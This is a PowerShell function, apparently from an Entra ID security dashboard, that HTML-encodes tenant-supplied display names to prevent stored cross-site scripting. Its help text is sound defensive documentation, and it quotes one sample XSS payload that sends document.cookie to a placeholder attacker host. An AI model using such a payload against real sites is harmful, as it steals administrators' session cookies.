function ConvertTo-EntraScopeHtml {
    <#
    .SYNOPSIS
        HTML-encodes a value. EVERY tenant-supplied string must pass through this before it
        reaches the dashboard.

    .DESCRIPTION
        THIS IS THE MOST SECURITY-CRITICAL FUNCTION IN THE DASHBOARD, so it is worth being
        explicit about what it prevents.

        Entra display names are attacker-influenceable. A guest can often set their own name,
        an app registration's name is chosen by whoever registered it, and any compromised
        account can rename itself. Nothing stops a display name being:

            <img src=x onerror="fetch('https://attacker.example/'+document.cookie)">

        Drop that straight into the report's HTML and you have built stored cross-site
        scripting that fires in the browser of the administrator reviewing security findings -
        the single highest-value browser in the organisation. The attacker never needs to reach
        your tooling; they just need to be named in your directory and wait for you to run a report.

        Encoding turns the dangerous characters into their harmless display equivalents:

            <   becomes  &lt;        so a tag never starts
            >   becomes  &gt;        so a tag never closes
            &   becomes  &amp;       so an entity is never forged
            "   becomes  &quot;      so an attribute never breaks out
            '   becomes  &#39;       so a single-quoted attribute never breaks out

        The name still READS correctly on screen. Only its ability to be parsed as markup is
        removed. This is the same reason a parameterised SQL query is safe: the value stays a
        value and never becomes syntax.

        .NET's WebUtility.HtmlEncode is used rather than a hand-rolled replace chain, because
        hand-rolled escaping is where this class of bug is reintroduced - miss one character,
        or apply the replacements in the wrong order (escaping & last re-breaks everything
        escaped before it), and the protection silently fails.
    #>
    [CmdletBinding()]
    [OutputType([string])]
    param(
        # AllowNull/AllowEmptyString matter: a null ObjectId or an empty Detail is completely
        # normal, and this function must return an empty string for those rather than throwing
        # and taking the whole report down over a blank field.
        [Parameter(Mandatory, ValueFromPipeline)]
        [AllowNull()]
        [AllowEmptyString()]
        $Value
    )

    process {
        if ($null -eq $Value) { return '' }

        # [System.Net.WebUtility] is part of .NET itself - no module, no dependency.
        return [System.Net.WebUtility]::HtmlEncode([string]$Value)
    }
}
